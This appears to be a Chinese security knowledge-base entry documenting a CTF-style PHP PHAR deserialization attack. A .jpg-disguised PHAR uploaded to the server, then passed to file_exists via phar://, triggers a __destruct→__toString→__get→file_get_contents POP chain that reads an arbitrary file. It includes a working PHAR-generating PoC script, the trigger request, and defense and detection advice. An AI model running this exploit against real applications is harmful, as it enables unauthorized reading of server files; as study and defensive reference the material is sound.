---
id: web-php-deserialization-phar-file-exists-destruct-tostring-get-file-get-contents
title: PHAR 反序列化：file_exists 传 phar:// 触发 metadata 反序列化，__destruct echo → __toString 读嵌套属性 → __get → file_get_contents 的 POP 链读任意文件
type: scenario
domain: web
path: web/php/deserialization
technique: phar-file-exists-destruct-tostring-get-file-get-contents
tags:
- php
- phar
- deserialization
- pop-chain
- file-upload
- file-read
- file-exists
- tostring
- file-get-contents
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-19'
verification:
  verified_by: V1383
  verified_at: '2026-12-19T11:34:44+08:00'
  notes: 已对照原文及关键截图(06 xxd test.phar、07 触发回显、11 响应与解码)核对：file_exists 触发 phar metadata 反序列化、C1e4r.__destruct→Show.__toString→Test.__get→file_get_contents 链、上传落点名 md5(文件名+REMOTE_ADDR).jpg、_show 过滤规则与原文一致。dedup 判 append_scenario 并人工对比 web-php-deserialization-phar-read-uploaded-image-pop-chain：触发函数(file_exists vs file_get_contents)、POP 链(读文件 base64 vs system)、上传命名均不同，非重复；姿势一(phar:// include 绕后缀)已按同场景 reject，合理。无比赛名/题目名/URL/文章ID泄漏；原文未给受影响版本，未填正确；domain==path首段。
url: /docs/web/php/deserialization/web-php-deserialization-phar-file-exists-destruct-tostring-get-file-get-contents/
draft: false
kb_aliases:
- phar:// file_exists 触发反序列化
- PHAR metadata 反序列化 POP 链
- __destruct __toString __get file_get_contents
- phar 反序列化读任意文件
- phar 元数据反序列化 file_exists
- phar jpg 上传 file_exists 触发
- 无需 unserialize 的 phar 反序列化
---

## 一句话结论

当应用把用户可控路径直接交给 `file_exists()`（或 `file_get_contents()` 等会打开 `phar://` 的文件函数）时，上传的 `.jpg` 若实为 PHAR 容器，打开它就会反序列化 metadata（不需要 `unserialize()`）；本例 metadata 对象构成 `C1e4r::__destruct`（echo `$this->str`）→ `Show::__toString`（读 `$this->str['str']->source`）→ `Test::__get('source')` → `get()` → `file_get_contents($this->params['source'])` 的 POP 链，读出 `/var/www/html/f1ag.php` 并 base64 回显，绕开 `_show()` 里针对 `f1ag` 的 `highlight_file` 过滤。

## 原理

- **Phar 结构与 metadata**：Phar 分四部分——stub（须以 `__HALT_COMPILER();` 结尾）、manifest（全局 manifest 中 “Serialized Phar Meta-data, stored in serialize() format”，自定义 metadata 以 `serialize()` 形式存放）、文件内容、签名（长度 16/20 字节 + flags + `GBMB` magic）。`setMetadata($o)` 即把对象序列化写入 manifest。
- **phar:// 触发反序列化**：用 `phar://` 伪协议流打开 Phar 文件时，PHP 会把 metadata 内容反序列化——无需应用调用 `unserialize()`（Black Hat 2018 公开的利用面）。系统文件操作函数大多支持伪协议流：`file_exists`、`file_get_contents` 等对 `phar://...` 路径都可能触发。原文小测试：`file_get_contents("phar://./test.phar/test.txt")` 触发 `Test::__destruct()` 回显 `test`。
- **本例触发点**（file.php）：`$file = $_GET["file"]; ... if(file_exists($file)) { $show = new Show(); $show->source = $file; $show->_show(); }`——`file_exists()` 收到 `phar://./upload/<hash>.jpg` 时打开归档 → 反序列化 metadata → POP 链在 `file_exists` 内就已执行。
- **POP 链三跳**：
  1. `C1e4r::__destruct()`：`$this->test = $this->str; echo $this->test;`——echo 对象触发 `__toString()`；
  2. `Show::__toString()`：`$content = $this->str['str']->source; return $content;`——`$this->str['str']` 是 Test 对象，访问不存在的属性 `source` → `Test::__get('source')`；
  3. `Test::__get($key)` → `get($key)`：从 `$this->params[$key]` 取值（缺省 `index.php`），再 `file_get($value)` → `base64_encode(file_get_contents($value))`。把 `params['source']` 设为 `/var/www/html/f1ag.php` 即读出目标文件并 base64 编码返回，经 `__toString` → `echo` 输出。
- **为什么绕过过滤**：`Show::_show()` 用 `preg_match('/http|https|file:|gopher|dict|\.\.|f1ag/i', $this->source)` 拦 `highlight_file`——但 `file_exists($file)` 先执行，链已读完文件；且 payload `file` 为 `phar://./upload/xxx.jpg`，不含 `f1ag`。
- **上传落点**：`upload_file_do()` 用 `$filename = md5($_FILES["file"]["name"].$_SERVER["REMOTE_ADDR"]).".jpg";` 重命名后 `move_uploaded_file` 到 `upload/`；`upload_file_check()` 只按扩展名白名单 `gif/jpeg/jpg/png` 放行。上传 phar 时把它改名为 `.jpg`，文件名可按 `md5(上传文件名+REMOTE_ADDR)` 计算。
- **Phar 生成**：`new Phar("test.phar")`（php.ini 需 `phar.readonly=Off`）→ `startBuffering()` → `setStub("<?php __HALT_COMPILER(); ?>")` → `setMetadata($obj)` → `addFromString(...)` → `stopBuffering()`（自动算签名）。

## 触发条件

- 可上传文件（扩展名白名单 gif/jpeg/jpg/png，无内容检查），上传目录与文件名可预测或可知。
- 存在把用户可控路径直接传给 `file_exists`/`file_get_contents` 等文件函数的调用（无 `..` 等前缀限制、未禁 `phar://`）。
- 目标类里有可用魔术方法链（本例 `__destruct` echo → `__toString` → `__get` → `file_get_contents`）。
- 目标 PHP 打开 phar 时仍会自动反序列化 metadata（PHP 8.0 起不再自动反序列化 metadata）。
- 本地制作 phar 需 `phar.readonly=Off`（仅影响攻击者端）。

## 利用步骤

1. 审计：`file_exists($file)` 的 `$file` 来自 `$_GET['file']`；`_show()` 的过滤拦不住触发阶段；`class.php` 中 `__destruct`/`__toString`/`__get` 链齐全。
2. 写 exp 生成 phar：`C1e4r->str = Show`；`Show->str = ['str' => Test]`；`Test->params['source'] = '/var/www/html/f1ag.php'`；`setMetadata($fun1)`。
3. 把 phar 改后缀 `.jpg` 上传（只查扩展名）；按 `md5(原文件名 + REMOTE_ADDR)` 得到 `upload/<md5>.jpg`。
4. 请求 `file.php?file=phar://./upload/<md5>.jpg`：`file_exists()` 打开 phar → metadata 反序列化 → POP 链 `file_get_contents('/var/www/html/f1ag.php')` → base64 字符串经 `__destruct` echo 输出。
5. Base64 解码得到 flag 内容。

## PoC

原文 exp（本地 PHP，需 `phar.readonly=Off`）：

```php
<?php
class C1e4r { public $test; public $str; }
class Show { public $source; public $str; }
class Test { public $file; public $params = array(); }

@unlink("test.phar");
$phar = new Phar("test.phar");
$phar->startBuffering();
$phar->setStub("<?php __HALT_COMPILER(); ?>");
$fun1 = new C1e4r();
$fun2 = new Show();
$fun3 = new Test();
$fun3->params['source'] = "/var/www/html/f1ag.php";
$fun2->str = array('str' => $fun3);
$fun1->str = $fun2;
$phar->setMetadata($fun1);
$phar->addFromString("test.txt", "test");
$phar->stopBuffering();
```

上传（改后缀 `.jpg`）后触发：

```text
GET /file.php?file=phar://./upload/<md5(上传文件名+REMOTE_ADDR)>.jpg
```

说明：原文截图显示响应回显了 `<?php __HALT_COMPILER(); ?>` 的 stub 与 base64 串，解码得到目标 php 源码；`/var/www/html/f1ag.php` 为原文靶场路径。

## 变体与关联

- 同原理不同链：[[web-php-deserialization-phar-read-uploaded-image-pop-chain]]（`file_get_contents` phar:// 触发）、[[web-php-deserialization-phar-wakeup-pregmatch-tostring-call-include-filter]]（同为上传 jpg + `file_exists` 触发，链不同）。
- 通用魔术方法链构造：[[web-php-deserialization-destruct-tostring-get-invoke-call-user-func]]（`__destruct`→`__toString`→`__get`→`__invoke`）、[[web-php-deserialization-destruct-tostring-set-invoke-pop-system]]。
- 触发面：`file_exists`/`file_get_contents` 之外还有 is_dir/is_file/finfo 等，见 [[web-php-deserialization-finfo-file-buffer-mime-content-type-phar-trigger]]、[[web-php-deserialization-phar-sourcechain-zip-pgsql-sinks]]。
- 变体：把 `params['source']` 换成任意文件路径读任意文件；`file_get` 的 base64 返回适合经 echo/`__toString` 输出。
- 边界：PHP 8.0+ 不再自动反序列化 metadata；phar 扩展被禁用、上传内容被校验/重编码、文件名不可预测时受阻。

## 检测与防御

- 防御：不要将用户可控路径直接传给 `file_exists`/`file_get_contents` 等文件函数；先做目录白名单 + `realpath`，拒绝 `phar://` 等流包装器；不需要时 `stream_wrapper_unregister('phar')`。
- 防御：上传不能只查扩展名，需按真实内容校验（`getimagesize`/重编码），重命名为不可预测并禁止上传目录被 Web 直接解析。
- 防御：消除 `__destruct`/`__toString`/`__get` 组成可控 sink 的魔术方法链；反序列化时使用 `allowed_classes` 白名单（本案非 `unserialize` 入口，重点是拆链）。
- 检测：请求参数含 `phar://`；上传图片内出现 `<?php __HALT_COMPILER();` / PHAR manifest；`file_exists`/`file_get_contents` 参数直接来自 `$_GET`。
